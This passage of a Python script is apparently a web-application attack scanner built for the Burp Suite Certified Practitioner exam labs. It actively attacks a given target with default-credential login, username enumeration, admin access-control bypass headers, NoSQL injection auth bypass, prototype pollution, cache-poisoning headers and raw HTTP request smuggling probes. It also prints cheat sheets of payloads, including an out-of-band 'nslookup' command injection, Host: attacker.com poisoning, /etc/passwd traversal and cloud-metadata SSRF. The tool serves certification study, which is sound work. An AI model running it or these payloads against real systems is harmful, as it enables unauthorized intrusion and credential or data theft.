                if alg in ("RS256", "RS384", "RS512", "PS256", "ES256"):
                    print(f"    {c(Color.YELLOW, '→ Asymmetric — test algorithm confusion (RS→HS)')}")
                    recon.add_finding("MEDIUM", "JWT", f"JWT with {alg} — test algorithm confusion")
                if "kid" in payload:
                    print(f"    {c(Color.YELLOW, '→ kid present — test path traversal')}")
                    recon.add_finding("MEDIUM", "JWT", f"JWT has kid field — test kid path traversal")
                if "exp" in payload:
                    import datetime
                    exp_time = datetime.datetime.fromtimestamp(payload["exp"])
                    print(f"    Expires: {exp_time}")
                if "sub" in payload:
                    print(f"    Subject: {c(Color.CYAN, payload['sub'])}")
            except Exception:
                print(f"    Payload: {c(Color.RED, '(decode failed)')}")

            print(f"    Signature: {parts[2][:40]}{'...' if len(parts[2]) > 40 else ''}")
            recon.add_finding("INFO", "JWT", f"JWT token found in cookie '{cookie_name}' — alg={header.get('alg', '?') if 'header' in dir() else '?'}")

        elif cookie_name == "session" or cookie_name in SESSION_COOKIE_NAMES:
            print(f"\n  Session cookie '{cookie_name}' analysis:")
            cookie_value_trimmed = cookie_value.strip()
            is_base64 = False
            try:
                decoded = base64.b64decode(cookie_value_trimmed + "=" * (-len(cookie_value_trimmed) % 4))
                is_base64 = True
                decoded_str = decoded.decode("utf-8", errors="replace")
                print(f"    Base64 decoded: {decoded_str[:120]}{'...' if len(decoded_str) > 120 else ''}")

                if decoded_str.startswith("{") and decoded_str.rstrip().endswith("}"):
                    try:
                        session_data = json.loads(decoded_str)
                        print(f"    {c(Color.GREEN, 'JSON session data:')} {json.dumps(session_data, indent=2)[:200]}")
                        for key in ["isAdmin", "admin", "role", "userid", "user", "username"]:
                            if key in session_data:
                                print(f"    {c(Color.YELLOW, key)}: {session_data[key]}")
                                recon.add_finding("INFO", "SESSION", f"Session contains '{key}': {session_data[key]}")
                        if "csrf" in session_data:
                            print(f"    CSRF token in session: {session_data['csrf']}")
                    except json.JSONDecodeError:
                        pass

                if decoded_str.startswith("a:") or decoded_str.startswith("O:"):
                    print(f"    {c(Color.RED, 'PHP serialized object detected!')}")
                    recon.add_finding("HIGH", "DESERIALIZATION", f"PHP serialized session in cookie '{cookie_name}'")

                if any(c in decoded_str for c in ["__proto__", "constructor"]):
                    print(f"    {c(Color.RED, 'Prototype pollution vectors in session!')}")
                    recon.add_finding("HIGH", "PROTOTYPE_POLLUTION", "Prototype pollution data in session cookie")

            except Exception:
                pass

            if not is_base64:
                print(f"    Raw value: {cookie_value[:80]}")
                if len(cookie_value) == 32 and all(c in "0123456789abcdef" for c in cookie_value):
                    print(f"    {c(Color.YELLOW, 'Looks like MD5 hash — may be crackable')}")
                    recon.add_finding("MEDIUM", "AUTH", f"Session cookie looks like MD5 hash — test crack")
                elif len(cookie_value) == 64 and all(c in "0123456789abcdef" for c in cookie_value):
                    print(f"    {c(Color.YELLOW, 'Looks like SHA-256 hash')}")
                    recon.add_finding("MEDIUM", "AUTH", f"Session cookie looks like SHA-256 hash")

        if "stay" in cookie_name.lower() or "remember" in cookie_name.lower():
            print(f"\n  Stay-logged-in cookie '{cookie_name}':")
            try:
                decoded = base64.b64decode(cookie_value + "=" * (-len(cookie_value) % 4))
                print(f"    Decoded: {decoded}")
                recon.add_finding("MEDIUM", "AUTH", f"Stay-logged-in cookie decodable: {decoded[:100]}")
            except Exception:
                pass

    print(f"\n  All session cookies for replay/modification:")
    cookie_header = "; ".join(f"{c.name}={c.value}" for c in recon.session.cookies if hasattr(c, 'name'))
    print(f"    Cookie: {cookie_header[:120]}{'...' if len(cookie_header) > 120 else ''}")


def phase3_test_auth(recon):
    section("PHASE 3: Authentication & Session Testing")

    if getattr(recon, 'logged_in', False):
        print(f"  Already logged in as {DEFAULT_CREDS} (from early check)")
    else:
        res = recon.get("/login")
        if res is None or res.status_code != 200:
            print("  /login not accessible")
            return

        csrf_match = re.search(r'name="csrf["\s]+value="([^"]+)"', res.text)
        if not csrf_match:
            csrf_match = re.search(r'value="([^"]+)"[^>]*name="csrf"', res.text)
        csrf_token = csrf_match.group(1) if csrf_match else ""

        username, password = DEFAULT_CREDS.split(":")
        data = {
            "csrf": csrf_token,
            "username": username,
            "password": password,
        }
        login_res = recon.post("/login", data=data)

        if login_res and login_res.status_code == 302:
            print(f"  {c(Color.GREEN, 'Default credentials work:')} {DEFAULT_CREDS}")
            recon.add_finding("HIGH", "AUTH", f"Default credentials valid: {DEFAULT_CREDS}")
            analyze_login_cookies(recon, login_res)
        else:
            print(f"  Default credentials ({DEFAULT_CREDS}): Failed")

    print("\n  Testing username enumeration...")
    usernames = ["admin", "root", "test", "user", "wiener", "carlos", "administrator"]
    existed_lengths = {}
    for uname in usernames:
        login_res = recon.get("/login")
        if login_res is None:
            continue
        csrf2 = re.search(r'name="csrf" value="([^"]+)"', login_res.text)
        csrf2_val = csrf2.group(1) if csrf2 else ""
        data = {"csrf": csrf2_val, "username": uname, "password": "wrongpassword123"}
        res = recon.post("/login", data=data)
        if res:
            resp_len = len(res.text)
            key = resp_len
            if key not in existed_lengths:
                existed_lengths[key] = []
            existed_lengths[key].append(uname)

    if existed_lengths:
        groups = {k: v for k, v in existed_lengths.items() if len(v) > 0}
        unique_lengths = sorted(groups.keys())
        if len(unique_lengths) >= 2:
            shortest_users = groups[unique_lengths[0]]
            print(f"  Possible valid users (different response length): {shortest_users}")
            recon.add_finding("MEDIUM", "AUTH", f"Possible user enumeration: {shortest_users}")

    print("\n  Checking for 2FA bypass...")
    res = recon.get("/my-account")
    if res and res.status_code == 200:
        recon.add_finding("HIGH", "AUTH", "2FA bypass: /my-account accessible directly")
    elif res and res.status_code in (302, 301):
        redirect_location = res.headers.get("Location", "")
        print(f"  /my-account redirects to: {redirect_location}")


def phase4_test_access_control(recon):
    section("PHASE 4: Access Control Testing")

    print("  Testing /admin access...")
    res = recon.get("/admin")
    if res and res.status_code == 200:
        recon.add_finding("HIGH", "ACCESS_CONTROL", "/admin accessible without auth")
    elif res and res.status_code in (403, 401):
        print("  /admin returns 403 - testing bypass headers...")
        for header_set in ACCESS_CONTROL_BYPASS_HEADERS:
            res = recon.get("/admin", headers=header_set)
            if res and res.status_code == 200:
                header_str = ", ".join(f"{k}: {v}" for k, v in header_set.items())
                recon.add_finding("CRITICAL", "ACCESS_CONTROL", f"Admin bypass with headers: {header_str}")

    print("\n  Testing method bypass on /admin...")
    for method in ["GET", "POST", "PUT", "PATCH", "DELETE", "TRACE", "OPTIONS"]:
        try:
            res = recon.session.request(method, f"{recon.target}/admin", timeout=5, allow_redirects=False)
            if res and res.status_code == 200 and method != "GET":
                recon.add_finding("HIGH", "ACCESS_CONTROL", f"Admin accessible via {method}")
        except Exception:
            pass

    print("\n  Testing IDOR (numeric IDs)...")
    for i in range(1, 5):
        res = recon.get(f"/user?id={i}")
        if res and res.status_code == 200:
            if "email" in res.text.lower() or "username" in res.text.lower():
                recon.add_finding("MEDIUM", "IDOR", f"User data accessible at /user?id={i}")

    print("\n  Testing role manipulation in cookies/JSON...")
    for payload in ['{"isAdmin":true}', '{"role":"admin"}', '{"admin":1}']:
        try:
            res = recon.session.post(
                f"{recon.target}/my-account",
                data=payload,
                headers={"Content-Type": "application/json"},
                timeout=5,
            )
            if res and res.status_code == 200 and "admin" in res.text.lower():
                recon.add_finding("HIGH", "ACCESS_CONTROL", f"Role manipulation works: {payload}")
        except Exception:
            pass


def phase4_2_test_business_logic(recon):
    section("PHASE 4.2: Business Logic Testing")
    cart_endpoints = ["/cart", "/basket", "/checkout"]
    for ep in cart_endpoints:
        res = recon.get(ep)
        if res and res.status_code == 200:
            print(f"  Cart endpoint found: {ep}")
            recon.add_finding("INFO", "BUSINESS_LOGIC", f"Cart endpoint: {ep}")

    print("\n  Checking for client-side price/quantity manipulation...")
    res = recon.get("/cart")
    if res and res.status_code == 200:
        price_inputs = re.findall(r'name=["\'](?:price|amount|total|cost)["\']', res.text, re.IGNORECASE)
        if price_inputs:
            recon.add_finding("MEDIUM", "BUSINESS_LOGIC", "Client-side price/amount input found in cart")

    for payload in ["-1", "0", "-5", "2147483647", "99999999"]:
        for param in ["quantity", "price", "amount"]:
            res = recon.get(f"/cart?{param}={payload}")
            if res and res.status_code == 200:
                pass


def phase5_advanced(recon):
    section("PHASE 5: Advanced Testing")

    print("  Testing GraphQL introspection...")
    try:
        res = recon.session.post(
            f"{recon.target}/graphql",
            data=GRAPHQL_INTROSPECTION,
            headers={"Content-Type": "application/json"},
            timeout=5,
        )
        if res and res.status_code == 200:
            try:
                data = res.json()
                if "__schema" in str(data):
                    recon.add_finding("HIGH", "GRAPHQL", "Introspection enabled - schema exposed")
                    print("    GraphQL introspection: ENABLED")
            except json.JSONDecodeError:
                pass
    except Exception:
        pass

    print("\n  Testing GraphQL batching...")
    batch_payload = '{"query":"query { br1: __typename }"}'
    try:
        res = recon.session.post(
            f"{recon.target}/graphql",
            data=f"[{batch_payload},{batch_payload}]",
            headers={"Content-Type": "application/json"},
            timeout=5,
        )
        if res and res.status_code == 200:
            print("    GraphQL batching: accepted")
    except Exception:
        pass

    print("\n  Testing NoSQL injection...")
    for ep in ["/login", "/api/login", "/api/auth"]:
        for payload_dict in NOSQL_PAYLOADS:
            try:
                login_res = recon.get("/login")
                csrf_match = re.search(r'name="csrf" value="([^"]+)"', login_res.text if login_res else "")
                csrf_val = csrf_match.group(1) if csrf_match else ""

                data = {
                    "csrf": csrf_val,
                    "username": "admin",
                    "password": json.dumps(payload_dict),
                }
                res = recon.post(ep, json={"username": "admin", "password": payload_dict})
                if res and res.status_code == 302:
                    recon.add_finding("CRITICAL", "NOSQL", f"NoSQL injection auth bypass at {ep}")
            except Exception:
                pass

    print("\n  Testing cache poisoning headers...")
    for header in CACHE_POISON_HEADERS:
        try:
            res = recon.get("", headers={header: "bscp-test.example.com"})
            if res:
                for check_header in ["X-Cache", "Cache-Control", "Age"]:
                    if check_header in res.headers:
                        print(f"    Cache-related header found when sending {header}: {check_header}: {res.headers[check_header]}")
        except Exception:
            pass

    print("\n  Testing prototype pollution...")
    pp_payloads = [
        "/?__proto__[foo]=bar",
        "/?constructor[prototype][foo]=bar",
        "/?__proto__.foo=bar",
    ]
    for payload in pp_payloads:
        try:
            res = recon.get(payload)
            if res and "foo" in res.text:
                recon.add_finding("MEDIUM", "PROTOTYPE_POLLUTION", f"Prototype pollution via: {payload}")
        except Exception:
            pass

    print("\n  Checking WebSocket endpoints...")
    ws_paths = ["/ws", "/websocket", "/chat", "/socket", "/live"]
    for ws_path in ws_paths:
        try:
            res = recon.get(ws_path)
            if res and res.status_code in (101, 200, 403):
                prefix = "ws" if recon.target.startswith("http://") else "wss"
                ws_url = f"{prefix}s://{recon.target[7:]}{ws_path}"
                print(f"    Possible WebSocket: {ws_url}")
                recon.add_finding("INFO", "WEBSOCKET", f"Possible WebSocket endpoint: {ws_path}")
        except Exception:
            pass

    print("\n  Testing OAuth endpoints...")
    oauth_paths = ["/oauth/callback", "/oauth/authorize", "/oauth/token", "/authenticate"]
    for oauth_ep in oauth_paths:
        res = recon.get(oauth_ep)
        if res and res.status_code in (200, 302, 401, 403):
            location = res.headers.get("Location", "")
            print(f"    {oauth_ep}: {res.status_code} {('→ ' + location) if location else ''}")
            if "redirect_uri" in location or "client_id" in location:
                recon.add_finding("MEDIUM", "OAUTH", f"OAuth endpoint found: {oauth_ep}")

    print("\n  Testing file upload endpoints...")
    upload_res = recon.get("")
    if upload_res:
        upload_forms = re.findall(r'<input[^>]*type=["\']file["\'][^>]*name=["\']([^"\']+)["\']', upload_res.text)
        if upload_forms:
            for field_name in upload_forms:
                print(f"    Upload field: {field_name}")
                recon.add_finding("INFO", "FILE_UPLOAD", f"File upload field: {field_name}")


def phase6_response_analysis(recon, baseline_res):
    section("PHASE 6: Response Analysis Summary")

    print("\n  Timing baseline:")
    times = []
    for _ in range(3):
        start = time.time()
        recon.get("")
        times.append(time.time() - start)
    avg_time = sum(times) / len(times)
    print(f"    Average response time: {avg_time:.3f}s")

    print("\n  Error message patterns:")
    res = recon.get("/'OR'1'='1")
    if res:
        error_indicators = [
            ("SQL Error", ["SQL syntax", "mysql", "SQLSTATE", "PDOException", "ORA-"]),
            ("SSTI Error", ["Template", "render", "jinja", "ERB"]),
            ("XXE Error", ["org.xml.sax", "XML parse error", "DOCTYPE"]),
            ("Deserialization", ["ClassNotFoundException", "ObjectInputStream", "unserialize"]),
            ("Path Traversal", ["FileNotFoundException", "No such file", "not found"]),
            ("Stack Trace", ["Traceback", "at ", "Exception in", "Stack Trace"]),
        ]
        for label, patterns in error_indicators:
            for pattern in patterns:
                if pattern.lower() in res.text.lower():
                    recon.add_finding("INFO", "ERROR_DISC", f"Error disclosure: {label}")


def generate_report(recon):
    section("RECON REPORT SUMMARY")

    severity_order = {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 2, "LOW": 3, "INFO": 4}
    sorted_findings = sorted(recon.findings, key=lambda x: severity_order.get(x["severity"], 5))

    counts = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0, "INFO": 0}
    for f in sorted_findings:
        counts[f["severity"]] = counts.get(f["severity"], 0) + 1

    print(f"\n  Findings by severity:")
    for sev in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
        if counts.get(sev, 0) > 0:
            col = {"CRITICAL": Color.RED, "HIGH": Color.RED, "MEDIUM": Color.YELLOW, "LOW": Color.BLUE, "INFO": Color.GREEN}.get(sev)
            print(f"    {c(col, sev)}: {counts[sev]}")

    print(f"\n  Detailed findings:")
    for f in sorted_findings:
        col = {"CRITICAL": Color.RED, "HIGH": Color.RED, "MEDIUM": Color.YELLOW, "LOW": Color.BLUE, "INFO": Color.GREEN}.get(f["severity"])
        print(f"    [{c(col, f['severity'])}] {f['category']}: {f['detail']}")

    print(f"\n  Tech Stack Identified:")
    for key, value in recon.tech_stack.items():
        print(f"    {key}: {c(Color.YELLOW, value)}")

    print(f"\n  Endpoints Found: {len(recon.endpoints)}")
    print(f"  Reflected Params: {len([p for p in recon.params if p.get('reflected')])}")
    print(f"  Forms Found: {len(recon.forms)}")
    print(f"  JS Files: {len(recon.js_urls)}")

    print(f"\n{c(Color.BOLD, 'Recommended Next Steps:')}")
    priority_tests = OrderedDict()

    for f in sorted_findings:
        if f["severity"] in ("CRITICAL", "HIGH") and f["category"] not in priority_tests:
            priority_tests[f["category"]] = f["detail"]

    if priority_tests:
        for i, (cat, detail) in enumerate(priority_tests.items(), 1):
            print(f"    {i}. Investigate {c(Color.YELLOW, cat)}: {detail}")
    else:
        print("    1. Manual testing with Burp Pro Active Scanner")
        print("    2. Use Param Miner on all endpoints")
        print("    3. Test CSRF, JWT, and session tokens manually")

    print(f"\n  {c(Color.DIM, 'Use this report to prioritize manual Burp Pro testing.')}")
    print(f"  {c(Color.DIM, 'Cross-reference with numbered cheat sheets (01-31) for exploitation steps.')}")


def phase_smuggling_detect(recon):
    section("PHASE: HTTP Request Smuggling Detection")
    parsed = urllib.parse.urlparse(recon.target)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    use_ssl = parsed.scheme == "https"

    def raw_send(raw_request, timeout=8):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        try:
            if use_ssl:
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                sock = ctx.wrap_socket(sock, server_hostname=host)
            sock.connect((host, port))
            sock.sendall(raw_request)
            resp = b""
            try:
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    resp += chunk
            except socket.timeout:
                pass
            return resp
        finally:
            sock.close()

    def time_request(req_bytes, timeout=5):
        start = time.time()
        try:
            raw_send(req_bytes, timeout=timeout)
            return time.time() - start
        except socket.timeout:
            return timeout
        except Exception as e:
            print(f"    Error: {e}")
            return 0

    bl_time = time_request(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: keep-alive\r\n\r\n".encode(), 5)
    print(f"  Baseline: {bl_time:.2f}s")

    threshold = 4.0
    found = False

    print("  [TE.CL] Transfer-Encoding front-end, Content-Length back-end...")
    t = time_request(
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"Transfer-Encoding: chunked\r\nContent-Length: 6\r\n"
        f"Connection: keep-alive\r\n\r\n0\r\nX\r\n".encode(), 5)
    vuln = t >= threshold
    if vuln:
        recon.add_finding("HIGH", "HTTP_SMUGGLING", "TE.CL request smuggling detected (timing)")
        found = True
    print(f"    {'VULNERABLE' if vuln else 'OK'} ({t:.2f}s)")

    print("  [CL.TE] Content-Length front-end, Transfer-Encoding back-end...")
    t = time_request(
        f"POST / HTTP/1.1\r\nHost: {host}\r\n"
        f"Content-Length: 4\r\nTransfer-Encoding: chunked\r\n"
        f"Connection: keep-alive\r\n\r\n1\r\nA\r\n0\r\n".encode(), 5)
    vuln = t >= threshold
    if vuln:
        recon.add_finding("HIGH", "HTTP_SMUGGLING", "CL.TE request smuggling detected (timing)")
        found = True
    print(f"    {'VULNERABLE' if vuln else 'OK'} ({t:.2f}s)")

    print("  [TE.TE] Obfuscated Transfer-Encoding...")
    obfs = [
        ("Leading space", f" Transfer-Encoding: chunked"),
        ("Tab before colon", f"Transfer-Encoding\t: chunked"),
        ("Trailing space", f"Transfer-Encoding : chunked"),
        ("Extra TE header", f"Transfer-Encoding: xchunked\r\nTransfer-Encoding: chunked"),
    ]
    for name, te_header in obfs:
        headers = (
            f"POST / HTTP/1.1\r\nHost: {host}\r\n"
            f"{te_header}\r\nContent-Length: 6\r\n"
            f"Connection: keep-alive\r\n\r\n0\r\nX\r\n"
        )
        t = time_request(headers.encode(), 5)
        vuln = t >= threshold
        if vuln:
            recon.add_finding("HIGH", "HTTP_SMUGGLING", f"TE.TE request smuggling via '{name}' (timing)")
            found = True
            print(f"    VULNERABLE via '{name}' ({t:.2f}s)")
        else:
            print(f"    OK via '{name}' ({t:.2f}s)")

    if not found:
        print("  No HTTP request smuggling detected via timing")

    print("\n  [Note] For confirmation, send smuggled payload then normal request on separate connection.")
    print("  [Note] Use Turbo Intruder (requestsPerConnection=2) for CL.0 / TE.0 detection.\n")


BSCP_STAGE_MAP = {
    1: {
        "xss": phase2_3_test_xss,
        "csrf": None,
        "clickjacking": None,
        "dom": None,
        "cors": None,
        "http_request_smuggling": phase_smuggling_detect,
        "access_control": phase4_test_access_control,
        "authentication": phase3_test_auth,
        "web_cache_poisoning": None,
        "http_host_header": None,
        "oauth": None,
        "jwt": None,
    },
    2: {
        "sqli": phase2_2_test_sqli,
        "xss": phase2_3_test_xss,
        "csrf": None,
        "clickjacking": None,
        "dom": None,
        "cors": None,
        "http_request_smuggling": phase_smuggling_detect,
        "access_control": phase4_test_access_control,
        "authentication": phase3_test_auth,
        "web_cache_poisoning": None,
        "http_host_header": None,
        "oauth": None,
        "jwt": None,
    },
    3: {
        "sqli": phase2_2_test_sqli,
        "xxe": phase2_6_test_xxe,
        "ssrf": phase2_5_test_ssrf,
        "os_command_injection": phase2_4_test_command_injection,
        "ssti": phase2_7_test_ssti,
        "directory_traversal": phase2_8_test_path_traversal,
        "insecure_deserialization": None,
        "file_upload": None,
    },
}

STAGE_CATEGORIES = {
    1: [
        "XSS", "CSRF", "Clickjacking", "DOM-based", "CORS",
        "HTTP Request Smuggling", "Access Control", "Authentication",
        "Web Cache Poisoning", "HTTP Host Header", "OAuth", "JWT",
    ],
    2: [
        "SQL Injection", "XSS", "CSRF", "Clickjacking", "DOM-based", "CORS",
        "HTTP Request Smuggling", "Access Control", "Authentication",
        "Web Cache Poisoning", "HTTP Host Header", "OAuth", "JWT",
    ],
    3: [
        "SQL Injection", "XXE", "SSRF", "OS Command Injection",
        "SSTI", "Directory Traversal", "Insecure Deserialization",
        "File Upload",
    ],
}


def run_stage(recon, stage, baseline_res):
    stage_map = BSCP_STAGE_MAP.get(stage)
    if not stage_map:
        print(c(Color.RED, f"  Invalid stage: {stage}"))
        return

    section(f"STAGE {stage} — Targeted Scan")
    print(f"  Categories for Stage {stage}: {', '.join(STAGE_CATEGORIES[stage])}")

    if stage in (1, 2):
        phase2_1_test_input_reflection(recon)
        for cat, func in stage_map.items():
            label = cat.upper().replace("_", " ")
            if func:
                print(f"\n  {c(Color.CYAN, '►')} Running: {label}")
                func(recon)
            else:
                print(f"  {c(Color.DIM, '►')} {label}: manual testing required (no automated check)")

    if stage == 3:
        phase2_1_test_input_reflection(recon)
        for cat, func in stage_map.items():
            label = cat.upper().replace("_", " ")
            if func:
                print(f"\n  {c(Color.CYAN, '►')} Running: {label}")
                func(recon)
            else:
                print(f"  {c(Color.DIM, '►')} {label}: manual testing required (no automated check)")

    section(f"STAGE {stage} — Manual Testing Reminders")
    if stage == 1:
        print("""  CSRF:
    - Delete CSRF token param entirely
    - Change POST → GET method
    - CRLF injection → Set-Cookie: csrf=fake

  Clickjacking:
    - Check X-Frame-Options / CSP frame-ancestors
    - If missing → frame overlay attack on sensitive actions

  DOM-based:
    - DOM Invader → check sources/sinks
    - postMessage without origin check
    - document.write / innerHTML with user input

  CORS:
    - Test Access-Control-Allow-Origin with attacker origin
    - Check if ACAO reflects Origin header
    - Test null origin: Origin: null

  HTTP Request Smuggling:
    - CL.TE / TE.CL detection
    - Turbo Intruder for CL.0 pause-based

  Web Cache Poisoning:
    - Param Miner → Guess unkeyed headers
    - Test X-Forwarded-Host, X-Host with exploit server

  HTTP Host Header:
    - Try Host: attacker.com
    - Try X-Forwarded-Host: attacker.com
    - Check password reset poisoning

  OAuth:
    - redirect_uri manipulation
    - Force profile linking via CSRF
    - SSRF via dynamic registration logo_uri

  JWT:
    - alg=none attack
    - Weak key cracking (hashcat -m 16500)
    - JWK injection / algorithm confusion""")

    elif stage == 2:
        print("""  SQL Injection (Stage 2 focus):
    - UNION-based data extraction
    - Blind boolean / time-based
    - OOB via Burp Collaborator
    - WAF bypass: %252f, comments /*!*/

  CSRF (deeper):
    - SameSite cookie bypass via sibling domain XSS
    - JSON content-type CSRF with text/html bypass

  Clickjacking (deeper):
    - Multi-step clickjacking (drag-and-drop)
    - Cookie bomb + clickjacking chain

  DOM-based (deeper):
    - Prototype pollution → DOM XSS gadgets
    - Web message XSS via postMessage

  CORS (deeper):
    - Trusted null origin exploitation
    - Insecure CORS + XSS chain on subdomain

  HTTP Request Smuggling (deeper):
    - H2.CL / H2.TE via HTTP/2
    - Browser desync attacks

  Web Cache Poisoning (deeper):
    - Multi-header cache poisoning chains
    - Parameter cloaking (; separator)
    - Fat GET body override

  HTTP Host Header (deeper):
    - Routing-based SSRF via Host
    - Host header + password reset poison chain

  OAuth (deeper):
    - Steal OAuth code via redirect_uri path traversal
    - postMessage leaking access_token

  JWT (deeper):
    - kid path traversal → /dev/null (empty key)
    - jku header injection
    - JWT session bypass""")

    elif stage == 3:
        print("""  XXE:
    - Blind XXE via parameter entities + Collaborator DTD
    - XInclude attacks in non-XML input
    - File upload → SVG/DOCX with XXE

  SSRF (Stage 3 focus):
    - Filter bypass: 127.1, 0x7f000001, 0177.0.0.1
    - URL encoding bypass: http://127.1/%2561dmin
    - DNS rebinding / open redirect to localhost
    - Cloud metadata: 169.254.169.254

  OS Command Injection:
    - Blind via time delay: | sleep 5
    - OOB via Collaborator: || nslookup x.burpcollaborator.net
    - Payloads in email, hostname, ping params

  SSTI (deeper):
    - Identify engine: {{7*7}} vs ${7*7} vs <%=7*7%>
    - RCE payloads per engine (Jinja2, Freemarker, ERB)
    - Sandbox escape techniques

  Directory Traversal (deeper):
    - Nested bypass: ....//....//
    - Double URL-encoding: ..%252f
    - Known prefix: /var/www/images/../../../
    - Null byte: ../../../etc/passwd%00.jpg

  Insecure Deserialization:
    - PHP: PHPGGC gadget chains → RCE
    - Java: ysoserial → RCE
    - Ruby: universal gadget (vakzz)
    - PHAR polyglot: upload JPG with embedded gadget
    - Edit serialized PHP session objects

  File Upload:
    - Content-Type spoof: image/jpeg + PHP body
    - .htaccess → AddType x-httpd-php .l33t
    - Null byte: file.php%00.jpg
    - Race condition: upload-then-delete (Turbo Intruder)
    - Polyglot: ExifTool PHP/JPG""")

    print(f"\n  {c(Color.DIM, 'Cross-reference with numbered cheat sheets (01-31) for full exploitation steps.')}")


def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description="BSCP Automated Initial Recon Script",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
stage options:
  --stage 1   Scan Stage 1 categories only (XSS, CSRF, Clickjacking, DOM, CORS,
              Smuggling, Access Control, Auth, Cache Poisoning, Host Header, OAuth, JWT)
  --stage 2   Scan Stage 2 categories only (SQL Injection plus all Stage 1 categories)
  --stage 3   Scan Stage 3 categories only (SQL Injection, XXE, SSRF, Command Injection,
              SSTI, Directory Traversal, Deserialization, File Upload)
  --stage all Run all phases (default)

credential options:
  --default-cred user:pass   Override default login credentials (default: wiener:peter)

examples:
  %(prog)s https://target.example.com --stage 1
  %(prog)s https://target.example.com --stage 3
  %(prog)s https://target.example.com --default-cred carlos:secret
  %(prog)s https://target.example.com --stage 2 --default-cred admin:password123
  %(prog)s https://target.example.com            (full scan, wiener:peter)
""",
    )
    parser.add_argument("target", help="Target URL (e.g. https://target.example.com)")
    parser.add_argument("--stage", type=int, choices=[1, 2, 3], default=None,
                        help="BSCP exam stage to scan (1, 2, or 3). Default: run all phases")
    parser.add_argument("--default-cred", type=str, default=None,
                        help="Default credentials as user:pass (e.g. wiener:peter). Default: wiener:peter")

    args = parser.parse_args()

    if args.default_cred:
        if ":" not in args.default_cred:
            print(c(Color.RED, "  [FATAL] --default-cred must be in user:pass format"))
            sys.exit(1)
        set_default_creds(args.default_cred)

    target = args.target
    if target.endswith("/"):
        target = target[:-1]

    if not target.startswith("http"):
        target = f"https://{target}"

    recon = ReconSession(target)

    print(f"  Target: {c(Color.BOLD, target)}")
    if args.stage:
        print(f"  Stage:  {c(Color.BOLD, str(args.stage))} ({', '.join(STAGE_CATEGORIES[args.stage])})")
    else:
        print(f"  Stage:  {c(Color.BOLD, 'ALL')} (full scan)")
    print(f"  Creds:  {c(Color.BOLD, DEFAULT_CREDS)}")
    print(f"  Time:   {time.strftime('%Y-%m-%d %H:%M:%S')}\n")

    try:
        baseline_res = phase0_check_connection(recon)

        if args.stage:
            phase1_4_analyze_response_headers(recon, baseline_res)
            phase1_2_identify_tech_stack(recon, baseline_res)
            phase1_1_discover_paths(recon)
            phase1_3_map_application(recon)

            try_default_login(recon)

            run_stage(recon, args.stage, baseline_res)

            phase6_response_analysis(recon, baseline_res)
            generate_report(recon)
        else:
            phase1_4_analyze_response_headers(recon, baseline_res)
            phase1_2_identify_tech_stack(recon, baseline_res)
            phase1_1_discover_paths(recon)
            phase1_3_map_application(recon)

            try_default_login(recon)

            phase2_1_test_input_reflection(recon)
            phase2_2_test_sqli(recon)
            phase2_3_test_xss(recon)
            phase2_4_test_command_injection(recon)
            phase2_5_test_ssrf(recon)
            phase2_6_test_xxe(recon)
            phase2_7_test_ssti(recon)
            phase2_8_test_path_traversal(recon)

            phase_smuggling_detect(recon)

            phase3_test_auth(recon)
            phase4_test_access_control(recon)
            phase4_2_test_business_logic(recon)

            phase5_advanced(recon)

            phase6_response_analysis(recon, baseline_res)

            generate_report(recon)

    except KeyboardInterrupt:
        print(f"\n\n{c(Color.YELLOW, '[!] Interrupted by user (Ctrl+C)')}")
        if recon.findings:
            print(f"{c(Color.DIM, 'Partial findings collected so far:')}")
            generate_report(recon)
        sys.exit(130)


if __name__ == "__main__":
    main()
